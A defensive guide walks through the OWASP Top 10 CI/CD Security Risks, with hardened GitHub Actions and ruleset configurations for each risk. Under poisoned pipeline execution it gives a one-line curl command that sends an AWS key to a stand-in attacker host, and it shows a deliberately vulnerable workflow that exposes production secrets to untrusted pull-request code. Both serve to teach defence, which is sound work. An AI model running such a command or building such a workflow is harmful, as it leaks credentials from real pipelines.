# OWASP Top 10 CI/CD Security Risks

The Continuous Integration and Continuous Delivery (CI/CD) ecosystem is the central nervous system of modern software engineering. It holds administrative access to production cloud environments, repository credentials, code signing certificates, and package registries. Over recent years, attackers have shifted their primary attack vector from exploiting application vulnerabilities to targeting the pipeline itself — because a single compromised pipeline can distribute malicious software to thousands of downstream customers (SolarWinds, Codecov, 3CX).

The [OWASP Top 10 CI/CD Security Risks](https://owasp.org/www-project-top-10-ci-cd-security-risks/) project provides an authoritative, community-driven taxonomy of the most critical vulnerabilities threatening delivery pipelines.

```text
       ┌─────────────────────────────────────────────────────────────┐
       │             OWASP Top 10 CI/CD Security Taxonomy            │
       └──────────────────────────────┬──────────────────────────────┘
                                      │
         ┌────────────────────────────┼────────────────────────────┐
         ▼                            ▼                            ▼
  Pipeline Integrity           Access & Secrets             System & Observability
  ├── CICD-SEC-1 (Flow Control)├── CICD-SEC-2 (IAM & Tokens)├── CICD-SEC-7 (System Config)
  ├── CICD-SEC-3 (Dep. Abuse)  ├── CICD-SEC-5 (PBAC Scope)  └── CICD-SEC-10 (Logging & Vis.)
  ├── CICD-SEC-4 (PPE Attacks) ├── CICD-SEC-6 (Cred Hygiene)
  ├── CICD-SEC-8 (3rd Party)   └── CICD-SEC-9 (Artifact Val)
```

---

## The Ten CI/CD Security Risks

### CICD-SEC-1: Insufficient Flow Control Mechanisms

#### The Risk

Insufficient flow control occurs when an attacker or insider can push unverified, unreviewed code or artifacts directly into production or sensitive registries without going through mandated validation steps, automated tests, or peer reviews.

#### Attack Vectors

- Directly pushing commits to `main` without branch protection.
- Modifying a CI workflow file in a feature branch that automatically triggers deployment without approval.
- Bypassing branch protection using admin overrides or repository bots with elevated write privileges.

#### Secure Configuration (GitHub Actions & GitLab CI)

Enforce branch rulesets requiring signed commits, pull request approvals from designated code owners, and passing status checks:

```json
// GitHub Branch Ruleset enforcement via API or Terraform
{
  "name": "Production Protection",
  "target": "branch",
  "enforcement": "active",
  "conditions": { "ref_name": { "include": ["refs/heads/main"] } },
  "rules": [
    { "type": "pull_request", "parameters": { "required_approving_review_count": 2, "dismiss_stale_reviews_on_push": true, "require_code_owner_review": true } },
    { "type": "required_status_checks", "parameters": { "strict_required_status_checks_policy": true, "required_status_checks": [{ "context": "security-gate" }] } },
    { "type": "non_fast_forward" },
    { "type": "deletion" }
  ]
}
```

---

### CICD-SEC-2: Inadequate Identity and Access Management

#### The Risk

Pipelines often run with broad identities that have excessive permissions across code repositories, container registries, and cloud infrastructure. If a step is compromised, the blast radius spans the entire cloud estate.

#### Attack Vectors

- Using a single AWS root or administrator IAM credential across all build and test jobs.
- Granting default `GITHUB_TOKEN` full read/write permissions at the organization or repository level.

#### Secure Configuration: OIDC Workload Identity & Minimal Scopes

```yaml
# Restrict default GITHUB_TOKEN scope at the workflow level
permissions: {}

jobs:
  deploy:
    runs-on: ubuntu-latest
    permissions:
      id-token: write   # Required to exchange token with AWS/GCP/Azure
      contents: read     # Read-only repository access
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - name: Authenticate to AWS via OIDC
        uses: aws-actions/configure-aws-credentials@e3ddf4a3c70b8976a20b47b4660cab77ea24b041 # v4.0.2
        with:
          role-to-assume: arn:aws:iam::123456789012:role/github-actions-production-deploy
          aws-region: us-east-1
          audience: sts.amazonaws.com
```

---

### CICD-SEC-3: Dependency Chain Abuse

#### The Risk

Build pipelines pull external packages (npm, PyPI, Maven, Go modules, Docker base images) during build execution. Attackers manipulate the dependency resolution logic to inject malicious code into the build process.

#### Attack Vectors

- **Dependency Confusion**: Publishing a public package on npmjs.com with the same name as an internal private company package.
- **Typosquatting**: Creating packages like `reqeusts` or `cross-env-utils`.
- **Compromised Maintainer Account**: An upstream dependency releases a backdoor patch.

#### Secure Configuration

- Require lockfiles and verify cryptographically signed hashes (`package-lock.json`, `poetry.lock`, `go.sum`).
- Enforce strict private registry routing using scoped packages (e.g., `@myorg/package`) and upstream cooldown policies (e.g. 7-day quarantine for new releases).

---

### CICD-SEC-4: Poisoned Pipeline Execution (PPE)

#### The Risk

Poisoned Pipeline Execution occurs when an attacker with repository write access (or a contributor submitting a pull request) manipulates pipeline definition files (`.github/workflows/`, `.gitlab-ci.yml`, `Jenkinsfile`) or build scripts (`Makefile`, `package.json` scripts) to execute arbitrary commands in the context of the build runner.

#### PPE Categories

1. **Direct PPE (D-PPE)**: The attacker directly edits the workflow file inside a branch or pull request to execute malicious code (e.g., `curl attacker.com/leak?token=$AWS_KEY`).
2. **Indirect PPE (I-PPE)**: The workflow file is immutable or protected, but the pipeline executes an external script (such as `npm test` or `./build.sh`) which the attacker modified in their pull request.
3. **Public PPE (3-PPE)**: An external fork pull request triggers a workflow with elevated privileges (such as GitHub's dangerous `pull_request_target` trigger without checkout sanitation).

#### Vulnerable Pattern vs. Secure Pattern (GitHub Actions)

```yaml
# ❌ DANGEROUS: Executes untrusted code with write secrets
on: pull_request_target
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }} # Untrusted PR code!
      - run: npm install && npm test                   # PPE: Executes untrusted postinstall scripts!
        env:
          RELEASE_TOKEN: ${{ secrets.PROD_API_KEY }}

# ✅ SECURE: Two-phase build and verification
on: pull_request
jobs:
  test:
    runs-on: ubuntu-latest
    permissions:
      contents: read # No access to environment or secrets
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
      - run: npm ci --ignore-scripts
      - run: npm test
```

---

### CICD-SEC-5: Insufficient Pipeline-Based Access Controls (PBAC)

#### The Risk

Pipelines often lack isolation between jobs and execution environments. A test job running untrusted code may share an environment, network namespace, or secrets volume with a production deployment job.

#### Mitigation

- Isolate execution runners: use ephemeral container runners (Kubernetes-based ARC - Actions Runner Controller) that spin up for a single job and are destroyed immediately upon completion.
- Tag and assign runners strictly by tier: low-trust runners for untrusted PRs; isolated, dedicated self-hosted runners in protected VPCs for production deployments.

---

### CICD-SEC-6: Insufficient Credential Hygiene

#### The Risk

Long-lived API keys, deploy tokens, and certificates leaked in console output, cached on persistent build nodes, or hardcoded in configuration files.

#### Defense in Depth

1. **Secret Scanning**: Block secrets before commit with `gitleaks` and in CI with GitHub Secret Scanning.
2. **Dynamic Log Masking**: Ensure runners automatically mask all environment secrets in logs.
3. **Short-lived Workload Identity**: Phase out long-lived credentials in favor of OIDC / Vault AppRole credentials with a 15-minute Time-To-Live (TTL).

---

### CICD-SEC-7: Insecure System Configuration

#### The Risk

Underlying CI/CD infrastructure components — such as self-hosted Jenkins controllers, GitLab Runners, or GitHub Actions Runner VMs — deployed with outdated software, unauthenticated endpoints, default administrative credentials, or root daemon privileges.

#### Hardening Requirements

- Remove Docker-in-Docker (`dind`) with privileged flags wherever possible; substitute with rootless container build tools like `kaniko` or `buildah`.
- Keep the CI/CD orchestration platform patched and monitored under your vulnerability management SLAs.

---

### CICD-SEC-8: Ungoverned Usage of 3rd Party Services

#### The Risk

Modern pipelines rely on thousands of community-authored actions, plugins, and SaaS integrations. An attacker compromising an obscure third-party action author can push a malicious minor release (e.g. `@v3` tag moving) that exfiltrates repository secrets.

#### Mitigation: Immutable Pinning & Allowlists

- Never reference mutable tags (e.g., `actions/checkout@v4`). Always pin to the full 40-character commit SHA.
- Use tools like `step-security/harden-runner` to block unauthorized egress traffic from third-party actions:

```yaml
steps:
  - name: Harden Runner Security
    uses: step-security/harden-runner@4d991eb9b905fa18b75a0950b44d52c45138098e # v2.11.0
    with:
      egress-policy: block
      allowed-endpoints: >
        api.github.com:443
        registry.npmjs.org:443
```

---

### CICD-SEC-9: Improper Artifact Integrity Validation

#### The Risk

Software binaries, packages, and container images created by the pipeline are modified or substituted by an adversary before they reach production deployment or package registries.

#### Mitigation

- Cryptographically sign all artifacts using **Sigstore Cosign**.
- Generate verifiable **SLSA Provenance** (see [SLSA Framework](2-3-6-5-SLSA-Framework.md)).
- Enforce signature and provenance checks at the Kubernetes admission controller layer using **Kyverno** or **Sigstore Policy Controller**.

---

### CICD-SEC-10: Insufficient Logging and Visibility

#### The Risk

Lack of audit logging and monitoring across pipeline triggers, runner network traffic, secret access events, and workflow modifications. In the event of a breach, forensic investigators cannot determine what was executed, when, or what secrets were stolen.

#### Mitigation

- Export all CI/CD audit logs (GitHub Organization Audit Log, GitLab Audit Events, Jenkins Access Logs) to a centralized SIEM / Splunk / OpenSearch repository with write-once/immutable storage.
- Alert in real-time on anomalies: changes to protected workflow directories, execution of runners during off-hours, and high-frequency secret lookups.

---

## CI/CD Security Matrix

| Risk ID | Title | Key Threat | Primary Defense | Verification Tool |
|---|---|---|---|---|
| **CICD-SEC-1** | Flow Control | Bypass review / direct push | Protected branches, signed commits | GitHub Rulesets, Allstar |
| **CICD-SEC-2** | Inadequate IAM | Excessive token blast radius | Minimal permissions, OIDC identity | zizmor, Semgrep |
| **CICD-SEC-3** | Dependency Abuse | Malicious upstream package | Lockfile hashing, cooldown window | Dependency-Track, Renovate |
| **CICD-SEC-4** | PPE (Poisoned Pipeline) | Arbitrary code execution | Safe trigger handling, CODEOWNERS | zizmor, Harden-Runner |
| **CICD-SEC-5** | Insufficient PBAC | Runner cross-contamination | Ephemeral runners, runner groups | Kubernetes ARC |
| **CICD-SEC-6** | Credential Hygiene | Leaked long-lived keys | Secret scanning, ephemeral OIDC | Gitleaks, Trufflehog |
| **CICD-SEC-7** | System Config | Compromised CI server | Hardened images, non-root builds | CIS Benchmarks, Trivy |
| **CICD-SEC-8** | Ungoverned 3rd Party | Supply chain action compromise | SHA pinning, egress filtering | StepSecurity, Dependabot |
| **CICD-SEC-9** | Artifact Validation | Tampered release image | Cryptographic signing, SLSA | Cosign, Kyverno |
| **CICD-SEC-10**| Logging & Visibility | Blind spot during breach | SIEM log streaming, tamper-proof logs| Falco, SIEM alerts |

---

## Maturity Progression

### Starter

- Enable branch protection on default branches with at least 1 mandatory pull request approval.
- Default `permissions: {}` on all GitHub Actions workflows.
- Run automated secret scanning pre-commit and in CI.
- Migrate cloud credentials from static long-lived access keys to cloud OIDC federation.

### Intermediate

- Pin 100% of third-party CI actions and plugins to immutable commit SHAs.
- Implement StepSecurity Harden-Runner with egress auditing on self-hosted and cloud runners.
- Protect workflow configuration directories (`.github/workflows/`) using `CODEOWNERS` requiring AppSec approval for changes.
- Scan workflow files with `zizmor` on every PR.
- Generate and sign container images using Sigstore Cosign.

### Advanced

- Transition to 100% ephemeral, isolated, single-use runner environments.
- Enforce egress blocking mode on all runners, allowing outbound network calls only to approved package repositories.
- Generate SLSA Level 3 verifiable provenance and reject unverified images at Kubernetes admission control.
- Stream real-time pipeline telemetry and audit events to an automated SIEM with alerting on anomalous token access.

---

## Metrics and KPIs

| Metric | Target | Frequency |
|---|---|---|
| % of default branches with enforced Rulesets / protection | 100% | Continuous |
| % of CI workflows using immutable SHA pinning | 100% | Weekly |
| % of deployments authenticated via ephemeral OIDC | 100% | Monthly |
| Mean Time to Detect (MTTD) unauthorized workflow modification | < 15 minutes | Continuous |
| OpenSSF Scorecard CI/CD checks score | >= 8.5 / 10 | Bi-weekly |

---

## Tools[^1]

### Open-source

- [Gitleaks](https://github.com/gitleaks/gitleaks) — Fast, regex-based secret detection in code repositories and CI.
- [OpenSSF Scorecard](https://github.com/ossf/scorecard) — Automated security scoring of pipeline and supply chain controls.
- [StepSecurity Harden-Runner](https://github.com/step-security/harden-runner) — Runtime security agent and network egress monitor for GitHub Actions runners.
- [zizmor](https://github.com/woodruffw/zizmor) — Static analysis security linter designed specifically for GitHub Actions workflows.

### Commercial

- [Cycode](https://cycode.com/) — Complete pipeline security posture management and secret governance across GitHub, GitLab, and Bitbucket.
- [Legit Security](https://www.legitsecurity.com/) — Software factory security posture management and pipeline threat detection.
- [Prisma Cloud](https://www.paloaltonetworks.com/prisma/cloud) (formerly Cider Security) — CI/CD security posture analysis and pipeline threat modeling.

---

### Links

[^1]: Listed in alphabetical order.
